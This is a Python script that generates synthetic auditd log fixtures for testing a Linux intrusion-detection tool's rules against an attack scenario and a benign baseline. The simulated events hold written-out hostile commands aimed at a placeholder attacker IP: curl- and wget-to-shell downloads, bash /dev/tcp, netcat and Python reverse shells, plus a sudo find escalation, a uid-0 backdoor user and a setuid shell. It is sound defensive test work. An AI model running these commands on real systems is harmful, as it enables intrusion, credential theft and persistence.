"""Write SYNTHETIC audit.log test fixtures that follow the real auditd format.

Why this exists: real fixtures need a lab VM (milestone M1). Until you have
captured real logs, these files let the parser, rules and tracer be tested
against logs that use the same record types, field names, hex encoding and
event grouping that auditd produces on Ubuntu x86_64.

Every action records which rules it SHOULD trigger (`expect=[...]`). The script
writes those into tests/fixtures/expected.json, and the tests check that
linux-hunt fires exactly those (rule, event) pairs: no misses, no extras.

Once you have real captures, put them next to these and write their expected
alerts by hand. Real data always beats synthetic data.

Run:  python lab/synth_fixtures.py
"""

from __future__ import annotations

import json
import socket
from dataclasses import dataclass, field, replace
from datetime import datetime, timezone
from pathlib import Path, PurePosixPath

OUT = Path(__file__).resolve().parent.parent / "tests" / "fixtures"
UNSET = 4294967295
SYS = {"execve": 59, "openat": 257, "unlinkat": 263, "renameat2": 316,
       "connect": 42, "fchmodat": 268, "exit_group": 231}


# --------------------------------------------------------------------------- #
# auditd encoding rules
# --------------------------------------------------------------------------- #

def enc(s: str) -> str:
    """Quote a string the way auditd does, or hex-encode it if it contains a
    space, a double quote, a control character or non-ASCII (kernel:
    audit_string_contains_control)."""
    if any(ord(c) <= 0x20 or ord(c) >= 0x7F or c == '"' for c in s):
        return s.encode().hex().upper()
    return f'"{s}"'


def proctitle(argv: list[str]) -> str:
    """argv joined by NUL bytes, cut to 128 bytes like the kernel does."""
    raw = "\x00".join(argv).encode()[:128]
    if len(argv) == 1 and b"\x00" not in raw:
        return enc(raw.decode())
    return raw.hex().upper()


def saddr_inet(ip: str, port: int) -> str:
    return (b"\x02\x00" + port.to_bytes(2, "big") + socket.inet_aton(ip) + b"\x00" * 8).hex().upper()


def saddr_unix(path: str) -> str:
    return (b"\x01\x00" + path.encode() + b"\x00").hex().upper()


@dataclass
class Proc:
    pid: int
    ppid: int
    exe: str
    argv: list[str]
    uid: int = 0
    euid: int | None = None
    gid: int = 0
    auid: int = UNSET
    ses: int = UNSET
    tty: str = "(none)"
    cwd: str = "/"

    @property
    def comm(self) -> str:
        return Path(self.exe).name[:15]  # comm is limited to 15 characters

    def child(self, pid: int, exe: str, argv: list[str], **kw) -> "Proc":
        """A new process forked from this one. It inherits uid, auid, session, tty, cwd."""
        return replace(self, pid=pid, ppid=self.pid, exe=exe, argv=argv, **kw)


# --------------------------------------------------------------------------- #
# A log being written
# --------------------------------------------------------------------------- #

@dataclass
class Log:
    name: str
    t: float
    serial: int = 1000
    lines: list[str] = field(default_factory=list)
    expected: list[dict] = field(default_factory=list)
    _inode: int = 400000

    def _header(self, rtype: str) -> str:
        return f"type={rtype} msg=audit({self.t:.3f}:{self.serial}):"

    def _path(self, item: int, name: str, nametype: str, mode: str = "0100644") -> str:
        self._inode += 7
        return (f"{self._header('PATH')} item={item} name={enc(name)} inode={self._inode} dev=08:02 "
                f"mode={mode} ouid=0 ogid=0 rdev=00:00 nametype={nametype} cap_fp=0 cap_fi=0 "
                f"cap_fe=0 cap_fver=0 cap_frootid=0")

    def _syscall(self, p: Proc, nr: int, args: tuple[int, ...], items: int, key: str | None,
                 success: str = "yes", exit_: int = 0) -> str:
        euid = p.uid if p.euid is None else p.euid
        a = list(args) + [0] * (4 - len(args))
        k = "(null)" if key is None else f'"{key}"'
        return (f"{self._header('SYSCALL')} arch=c000003e syscall={nr} success={success} exit={exit_} "
                f"a0={a[0]:x} a1={a[1]:x} a2={a[2]:x} a3={a[3]:x} items={items} ppid={p.ppid} "
                f"pid={p.pid} auid={p.auid} uid={p.uid} gid={p.gid} euid={euid} suid={euid} "
                f"fsuid={euid} egid={p.gid} sgid={p.gid} fsgid={p.gid} tty={p.tty} ses={p.ses} "
                f"comm={enc(p.comm)} exe={enc(p.exe)} subj=unconfined key={k}")

    def _finish(self, lines: list[str], p: Proc | None, expect: list[str], with_eoe: bool = True) -> None:
        if p is not None:
            lines.append(f"{self._header('PROCTITLE')} proctitle={proctitle(p.argv)}")
        if with_eoe:
            lines.append(f"{self._header('EOE')}")
        self.lines.extend(lines)
        for rule in expect:
            self.expected.append({"rule": rule, "serial": self.serial})
        self.serial += 1
        self.t += 0.211

    def wait(self, seconds: float) -> None:
        self.t += seconds

    # ---- actions ----------------------------------------------------------

    def exec(self, p: Proc, expect: list[str] = (), key: str = "exec", script: str | None = None) -> Proc:
        """execve. For a script, exe is the interpreter and PATH item 0 is the script."""
        items = 3 if script else 2
        lines = [self._syscall(p, SYS["execve"], (0x55D4C1B2E0A0, 0x55D4C1B2F2C0, 0x55D4C1B30010, 8), items, key)]
        args = " ".join(f"a{i}={enc(a)}" for i, a in enumerate(p.argv))
        lines.append(f"{self._header('EXECVE')} argc={len(p.argv)} {args}")
        lines.append(f"{self._header('CWD')} cwd={enc(p.cwd)}")
        binaries = ([script] if script else []) + [p.exe, "/lib64/ld-linux-x86-64.so.2"]
        for i, name in enumerate(binaries):
            lines.append(self._path(i, name, "NORMAL", "0100755"))
        self._finish(lines, p, list(expect))
        return p

    def open(self, p: Proc, path: str, write: bool, key: str, expect: list[str] = (),
             create: bool = False) -> None:
        flags = 0x441 if write else 0  # O_WRONLY|O_CREAT|O_APPEND, or O_RDONLY
        items = 2 if write else 1
        lines = [self._syscall(p, SYS["openat"], (0xFFFFFF9C, 0x7FFC2A1B3E10, flags, 0x1B6), items, key, exit_=3)]
        lines.append(f"{self._header('CWD')} cwd={enc(p.cwd)}")
        if write:
            lines.append(self._path(0, str(PurePosixPath(path).parent) + "/", "PARENT", "040755"))
            lines.append(self._path(1, path, "CREATE" if create else "NORMAL"))
        else:
            lines.append(self._path(0, path, "NORMAL", "0100640"))
        self._finish(lines, p, list(expect))

    def unlink(self, p: Proc, path: str, key: str = "delete", expect: list[str] = ()) -> None:
        lines = [self._syscall(p, SYS["unlinkat"], (0xFFFFFF9C, 0x5612A3B4C010, 0), 2, key)]
        lines.append(f"{self._header('CWD')} cwd={enc(p.cwd)}")
        lines.append(self._path(0, str(PurePosixPath(path).parent) + "/", "PARENT", "040700"))
        lines.append(self._path(1, path, "DELETE"))
        self._finish(lines, p, list(expect))

    def rename(self, p: Proc, src: str, dst: str, key: str, expect: list[str] = ()) -> None:
        lines = [self._syscall(p, SYS["renameat2"], (0xFFFFFF9C, 0x7FFC10, 0xFFFFFF9C, 0x7FFC40), 4, key)]
        lines.append(f"{self._header('CWD')} cwd={enc(p.cwd)}")
        for i, (name, nt) in enumerate([(str(PurePosixPath(src).parent) + "/", "PARENT"),
                                        (str(PurePosixPath(dst).parent) + "/", "PARENT"),
                                        (src, "DELETE"), (dst, "CREATE")]):
            lines.append(self._path(i, name, nt, "040755" if nt == "PARENT" else "0100440"))
        self._finish(lines, p, list(expect))

    def connect(self, p: Proc, ip: str | None = None, port: int = 0, unix: str | None = None,
                expect: list[str] = (), success: str = "yes") -> None:
        exit_ = 0 if success == "yes" else -115  # -EINPROGRESS for non-blocking sockets
        lines = [self._syscall(p, SYS["connect"], (3, 0x7FFE5C3A1B20, 0x10), 0, "net", success, exit_)]
        saddr = saddr_unix(unix) if unix else saddr_inet(ip, port)
        lines.append(f"{self._header('SOCKADDR')} saddr={saddr}")
        self._finish(lines, p, list(expect))

    def chmod(self, p: Proc, path: str, mode: int, expect: list[str] = ()) -> None:
        lines = [self._syscall(p, SYS["fchmodat"], (0xFFFFFF9C, 0x55E0C2A3B4C0, mode), 1, "perm_mod")]
        lines.append(f"{self._header('CWD')} cwd={enc(p.cwd)}")
        lines.append(self._path(0, path, "NORMAL", "0100755"))
        self._finish(lines, p, list(expect))

    def exit(self, p: Proc) -> None:
        self._finish([self._syscall(p, SYS["exit_group"], (0,), 0, "exit")], p, [])

    def user_event(self, rtype: str, p: Proc, op: str, acct: str, addr: str, res: str = "success",
                   auid: int | None = None, ses: int | None = None) -> None:
        a = p.auid if auid is None else auid
        s = p.ses if ses is None else ses
        line = (f"{self._header(rtype)} pid={p.pid} uid=0 auid={a} ses={s} subj=unconfined "
                f"msg='op={op} acct={enc(acct)} exe={enc(p.exe)} hostname={addr} addr={addr} "
                f"terminal=ssh res={res}'")
        self._finish([line], None, [], with_eoe=False)

    def write(self) -> None:
        OUT.mkdir(parents=True, exist_ok=True)
        # newline="\n": keep LF endings on Windows too, so CI's regenerate-and-diff check passes.
        (OUT / f"{self.name}.log").write_text("\n".join(self.lines) + "\n", encoding="utf-8", newline="\n")


def start(name: str, hour: int, minute: int = 0) -> Log:
    t = datetime(2026, 12, 7, hour, minute, tzinfo=timezone.utc).timestamp()
    return Log(name=name, t=t)


ATTACKER = "198.51.100.23"   # documentation-only IP range (RFC 5737)
SSH_CLIENT = "203.0.113.50"  # documentation-only IP range


# --------------------------------------------------------------------------- #
# Scenario: web app compromise -> root -> persistence -> cleanup
# --------------------------------------------------------------------------- #

def intrusion() -> Log:
    log = start("intrusion", 14, 2)
    cron = Proc(700, 1, "/usr/sbin/cron", ["/usr/sbin/cron", "-f", "-P"])
    app = Proc(900, 1, "/usr/bin/python3.12", ["/usr/bin/python3", "/srv/app/app.py"],
               uid=33, gid=33, cwd="/srv/app")  # www-data, started by systemd: no login, auid unset
    log.exec(app)
    log.wait(3600)

    # 1. Command injection: the web app runs a shell that downloads and runs a script.
    sh1 = log.exec(app.child(2101, "/usr/bin/dash",
                             ["sh", "-c", f"curl -s http://{ATTACKER}/x.sh | sh"]), expect=["LH-005"])
    curl = log.exec(sh1.child(2102, "/usr/bin/curl", ["curl", "-s", f"http://{ATTACKER}/x.sh"]))
    log.connect(curl, ATTACKER, 80)
    sh2 = log.exec(sh1.child(2103, "/usr/bin/dash", ["sh"]))

    # 2. The script opens a reverse shell back to the attacker.
    rev = log.exec(sh2.child(2104, "/usr/bin/bash",
                             ["bash", "-c", f"bash -i >& /dev/tcp/{ATTACKER}/4444 0>&1"]), expect=["LH-004"])
    log.connect(rev, ATTACKER, 4444, expect=["LH-004"])
    rev = log.exec(replace(rev, argv=["bash", "-i"]))  # same pid: bash execs itself
    log.wait(40)

    # 3. Hands-on keyboard: look around, then abuse a sudo rule for find.
    for pid, exe, argv in [(2110, "/usr/bin/id", ["id"]),
                           (2111, "/usr/bin/uname", ["uname", "-a"]),
                           (2112, "/usr/bin/sudo", ["sudo", "-l"])]:
        log.exec(rev.child(pid, exe, argv))
        log.wait(5)
    sudo = log.exec(rev.child(2113, "/usr/bin/sudo",
                              ["sudo", "find", ".", "-exec", "/bin/sh", "-p", "\\;", "-quit"], euid=0))
    find = log.exec(sudo.child(2114, "/usr/bin/find", ["find", ".", "-exec", "/bin/sh", "-p", "\\;", "-quit"],
                               uid=0, euid=0, gid=0))
    root = log.exec(find.child(2115, "/usr/bin/dash", ["/bin/sh", "-p"]))
    log.wait(20)

    # 4. As root: steal hashes, add a backdoor account, keys, cron, setuid shell.
    cat = log.exec(root.child(2120, "/usr/bin/cat", ["cat", "/etc/shadow"]))
    log.open(cat, "/etc/shadow", write=False, key="shadow", expect=["LH-007"])
    log.wait(15)
    ua = log.exec(root.child(2121, "/usr/sbin/useradd",
                             ["useradd", "-o", "-u", "0", "-g", "0", "-M", "-s", "/bin/bash", "sysupd"]),
                  expect=["LH-002"])
    log.open(ua, "/etc/passwd", write=True, key="identity")   # filtered: it's useradd
    log.open(ua, "/etc/shadow", write=True, key="shadow")     # filtered: it's useradd
    log.wait(10)
    log.exec(root.child(2122, "/usr/bin/mkdir", ["mkdir", "-p", "/root/.ssh"]))
    log.open(root, "/root/.ssh/authorized_keys", write=True, key="ssh_keys", create=True, expect=["LH-006"])
    log.open(root, "/etc/cron.d/sysupd", write=True, key="cron", create=True, expect=["LH-001"])
    log.exec(root.child(2123, "/usr/bin/cp", ["cp", "/bin/bash", "/var/tmp/.bash"]))
    chm = log.exec(root.child(2124, "/usr/bin/chmod", ["chmod", "4755", "/var/tmp/.bash"]))
    log.chmod(chm, "/var/tmp/.bash", 0o4755, expect=["LH-008"])

    # 5. Cover tracks.
    rm = log.exec(root.child(2125, "/usr/bin/rm", ["rm", "-f", "/root/.bash_history"]), expect=["LH-003"])
    log.unlink(rm, "/root/.bash_history", expect=["LH-003"])
    log.wait(1800)

    # 6. Much later, pid 2120 is reused by an unrelated cron job (tests pid reuse).
    log.exec(cron.child(2120, "/usr/sbin/logrotate", ["/usr/sbin/logrotate", "/etc/logrotate.conf"]))
    return log


# --------------------------------------------------------------------------- #
# One fixture per rule, with variants the scenario doesn't cover
# --------------------------------------------------------------------------- #

def alice_shell(log: Log) -> Proc:
    """alice logs in over SSH and gets a bash shell (auid=1001, session 4)."""
    sshd = Proc(1490, 812, "/usr/sbin/sshd", ["sshd: alice [priv]"])
    log.user_event("USER_AUTH", sshd, "PAM:authentication", "alice", SSH_CLIENT)
    log.user_event("USER_LOGIN", sshd, "login", "alice", SSH_CLIENT, auid=1001, ses=4)
    return log.exec(Proc(1501, 1495, "/usr/bin/bash", ["-bash"], uid=1001, gid=1001,
                         auid=1001, ses=4, tty="pts0", cwd="/home/alice"))


def rule_fixtures() -> list[Log]:
    logs = []

    log = start("attack_LH-001", 9)
    sh = alice_shell(log)
    ct = log.exec(sh.child(1600, "/usr/bin/crontab", ["crontab", "-e"]))
    log.open(ct, "/var/spool/cron/crontabs/tmp.Xa81", write=True, key="cron", create=True, expect=["LH-001"])
    log.rename(ct, "/var/spool/cron/crontabs/tmp.Xa81", "/var/spool/cron/crontabs/alice", key="cron",
               expect=["LH-001"])
    logs.append(log)

    log = start("attack_LH-002", 9)
    sh = alice_shell(log)
    root = log.exec(sh.child(1610, "/usr/bin/sudo", ["sudo", "-i"], euid=0))
    rsh = log.exec(root.child(1611, "/usr/bin/bash", ["-bash"], uid=0, euid=0, gid=0))
    log.open(rsh, "/etc/passwd", write=True, key="identity", expect=["LH-002"])  # echo ... >> /etc/passwd
    log.exec(rsh.child(1612, "/usr/sbin/usermod", ["usermod", "--uid=0", "-o", "backup"]), expect=["LH-002"])
    logs.append(log)

    log = start("attack_LH-003", 9)
    sh = alice_shell(log)
    ln = log.exec(sh.child(1620, "/usr/bin/ln", ["ln", "-sf", "/dev/null", "/home/alice/.bash_history"]),
                  expect=["LH-003"])
    log.unlink(ln, "/home/alice/.bash_history", expect=["LH-003"])
    log.exec(sh.child(1621, "/usr/bin/shred", ["shred", "-u", "/home/alice/.zsh_history"]), expect=["LH-003"])
    logs.append(log)

    log = start("attack_LH-004", 9)
    sh = alice_shell(log)
    log.exec(sh.child(1630, "/usr/bin/nc.openbsd", ["nc", ATTACKER, "4444", "-e", "/bin/bash"]),
             expect=["LH-004"])
    py = log.exec(sh.child(1631, "/usr/bin/python3.12",
                           ["python3", "-c", f"import socket,os,pty;s=socket.socket();s.connect(('{ATTACKER}',"
                            "443));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn('/bin/bash')"]),
                  expect=["LH-004"])
    log.connect(py, ATTACKER, 443)  # python, not a shell: the connect alone doesn't fire
    # An obfuscated command line (base64) that the string patterns miss...
    b = log.exec(sh.child(1632, "/usr/bin/bash", ["bash", "-c", "echo YmFzaCAtaQ== | base64 -d | bash"]))
    # ...but the behaviour (a shell calling connect) still gets caught. Non-blocking: success=no.
    log.connect(replace(b, pid=1633, ppid=1632, argv=["bash"]), ATTACKER, 8443, success="no", expect=["LH-004"])
    logs.append(log)

    log = start("attack_LH-005", 9)
    sh = alice_shell(log)
    log.exec(sh.child(1640, "/usr/bin/bash", ["bash", "-c", f"wget -qO- http://{ATTACKER}/i | sudo bash"]),
             expect=["LH-005"])
    log.exec(sh.child(1641, "/usr/bin/bash", ["bash", "-c", f"sh -c \"$(curl -fsSL http://{ATTACKER}/i)\""]),
             expect=["LH-005"])
    logs.append(log)

    log = start("attack_LH-006", 9)
    sh = alice_shell(log)
    log.open(sh, "/home/alice/.ssh/authorized_keys", write=True, key="ssh_keys", expect=["LH-006"])
    logs.append(log)

    log = start("attack_LH-007", 9)
    sh = alice_shell(log)
    root = log.exec(sh.child(1660, "/usr/bin/sudo", ["sudo", "cp", "/etc/shadow", "/tmp/s"], euid=0))
    cp = log.exec(root.child(1661, "/usr/bin/cp", ["cp", "/etc/shadow", "/tmp/s"], uid=0, euid=0))
    log.open(cp, "/etc/shadow", write=False, key="shadow", expect=["LH-007"])
    py = log.exec(root.child(1662, "/usr/bin/python3.12", ["python3", "-c", "print(open('/etc/gshadow').read())"],
                             uid=0, euid=0))
    log.open(py, "/etc/gshadow", write=False, key="shadow", expect=["LH-007"])
    logs.append(log)

    log = start("attack_LH-008", 9)
    sh = alice_shell(log)
    root = log.exec(sh.child(1670, "/usr/bin/sudo", ["sudo", "-i"], euid=0))
    rsh = log.exec(root.child(1671, "/usr/bin/bash", ["-bash"], uid=0, euid=0, gid=0))
    tee = log.exec(rsh.child(1672, "/usr/bin/tee", ["tee", "-a", "/etc/sudoers.d/90-alice"]))
    log.open(tee, "/etc/sudoers.d/90-alice", write=True, key="sudoers", create=True, expect=["LH-008"])
    chm = log.exec(rsh.child(1673, "/usr/bin/chmod", ["chmod", "u+s", "/usr/bin/python3.12"]))
    log.chmod(chm, "/usr/bin/python3.12", 0o4755, expect=["LH-008"])
    chm2 = log.exec(rsh.child(1674, "/usr/bin/chmod", ["chmod", "6755", "/tmp/x"]))
    log.chmod(chm2, "/tmp/x", 0o6755, expect=["LH-008"])
    logs.append(log)

    return logs


# --------------------------------------------------------------------------- #
# Baseline: a normal admin day. NO rule may fire on this.
# --------------------------------------------------------------------------- #

def baseline() -> Log:
    log = start("baseline", 8)
    cron = Proc(700, 1, "/usr/sbin/cron", ["/usr/sbin/cron", "-f", "-P"])
    sshd = Proc(812, 1, "/usr/sbin/sshd", ["sshd: /usr/sbin/sshd -D [listener] 0 of 10-100 startups"])
    # unix_chkpwd reads shadow to check alice's password: normal.
    chk = log.exec(sshd.child(1488, "/usr/sbin/unix_chkpwd", ["/usr/sbin/unix_chkpwd", "alice", "nullok"]))
    log.open(chk, "/etc/shadow", write=False, key="shadow")
    sh = alice_shell(log)
    for pid, exe, argv in [(1700, "/usr/bin/ls", ["ls", "-la"]),
                           (1701, "/usr/bin/git", ["git", "status"]),
                           (1702, "/usr/bin/cat", ["cat", "/home/alice/notes.txt"])]:
        log.exec(sh.child(pid, exe, argv))
    vim = log.exec(sh.child(1703, "/usr/bin/vim.basic", ["vim", "notes.txt"]))
    log.open(vim, "/home/alice/notes.txt", write=True, key="home_write")
    log.exit(vim)

    # Normal downloads: no pipe into a shell.
    curl = log.exec(sh.child(1704, "/usr/bin/curl", ["curl", "-O", "https://example.com/tool.tar.gz"]))
    log.connect(curl, "93.184.215.14", 443)

    # A shell talking to a UNIX socket (name lookup) is normal; only IP connects count.
    log.connect(sh, unix="/run/systemd/resolve/io.systemd.Resolve")

    # Package install: dpkg writes a cron file and ships a setuid binary.
    sudo = log.exec(sh.child(1710, "/usr/bin/sudo", ["sudo", "apt-get", "install", "-y", "sysstat"], euid=0))
    apt = log.exec(sudo.child(1711, "/usr/bin/apt-get", ["apt-get", "install", "-y", "sysstat"], uid=0, euid=0))
    http = log.exec(apt.child(1712, "/usr/lib/apt/methods/http", ["/usr/lib/apt/methods/http"]))
    log.connect(http, "91.189.91.83", 80)
    dpkg = log.exec(apt.child(1713, "/usr/bin/dpkg", ["/usr/bin/dpkg", "--status-fd", "23", "--configure",
                                                      "sysstat"]))
    log.open(dpkg, "/etc/cron.d/sysstat", write=True, key="cron", create=True)
    log.chmod(dpkg, "/usr/lib/sysstat/sadc", 0o4755)

    # Admin edits sudoers properly with visudo.
    sudo = log.exec(sh.child(1720, "/usr/bin/sudo", ["sudo", "visudo"], euid=0))
    vis = log.exec(sudo.child(1721, "/usr/sbin/visudo", ["visudo"], uid=0, euid=0))
    log.open(vis, "/etc/sudoers.tmp", write=True, key="sudoers", create=True)
    log.rename(vis, "/etc/sudoers.tmp", "/etc/sudoers", key="sudoers")

    # Admin creates a normal user and sets its password.
    sudo = log.exec(sh.child(1730, "/usr/bin/sudo", ["sudo", "useradd", "-m", "-u", "1002", "bob"], euid=0))
    ua = log.exec(sudo.child(1731, "/usr/sbin/useradd", ["useradd", "-m", "-u", "1002", "bob"], uid=0, euid=0))
    log.open(ua, "/etc/passwd", write=True, key="identity")
    log.open(ua, "/etc/shadow", write=True, key="shadow")
    sudo = log.exec(sh.child(1732, "/usr/bin/sudo", ["sudo", "passwd", "bob"], euid=0))
    pw = log.exec(sudo.child(1733, "/usr/bin/passwd", ["passwd", "bob"], uid=0, euid=0))
    log.open(pw, "/etc/shadow", write=True, key="shadow")

    # Ordinary chmod and file deletes.
    chm = log.exec(sh.child(1740, "/usr/bin/chmod", ["chmod", "755", "deploy.sh"]))
    log.chmod(chm, "/home/alice/deploy.sh", 0o755)
    rm = log.exec(sh.child(1741, "/usr/bin/rm", ["rm", "/tmp/build.log"]))
    log.unlink(rm, "/tmp/build.log")

    # alice's own key pair (not authorized_keys).
    kg = log.exec(sh.child(1750, "/usr/bin/ssh-keygen", ["ssh-keygen", "-t", "ed25519"]))
    log.open(kg, "/home/alice/.ssh/id_ed25519", write=True, key="ssh_keys", create=True)

    # Daily cron jobs run scripts *from* /etc/cron.daily. Running isn't writing.
    rp_sh = log.exec(cron.child(1800, "/usr/bin/dash", ["/bin/sh", "-c", "test -x /usr/sbin/anacron || "
                                                       "run-parts --report /etc/cron.daily"]))
    rp = log.exec(rp_sh.child(1801, "/usr/bin/run-parts", ["run-parts", "--report", "/etc/cron.daily"]))
    log.exec(rp.child(1802, "/usr/bin/dash", ["/bin/sh", "/etc/cron.daily/apt-compat"]),
             script="/etc/cron.daily/apt-compat")

    # App server talking to its database.
    py = log.exec(sh.child(1810, "/usr/bin/python3.12", ["python3", "manage.py", "runserver"]))
    log.connect(py, "10.0.0.5", 5432)
    return log


def main() -> None:
    logs = [intrusion(), baseline(), *rule_fixtures()]
    expected = {}
    for log in logs:
        log.write()
        expected[log.name] = log.expected
    (OUT / "expected.json").write_text(json.dumps(expected, indent=2) + "\n", encoding="utf-8", newline="\n")
    for log in logs:
        print(f"{log.name:<16} {log.serial - 1000:>3} events  {len(log.expected):>2} expected alerts")


if __name__ == "__main__":
    main()
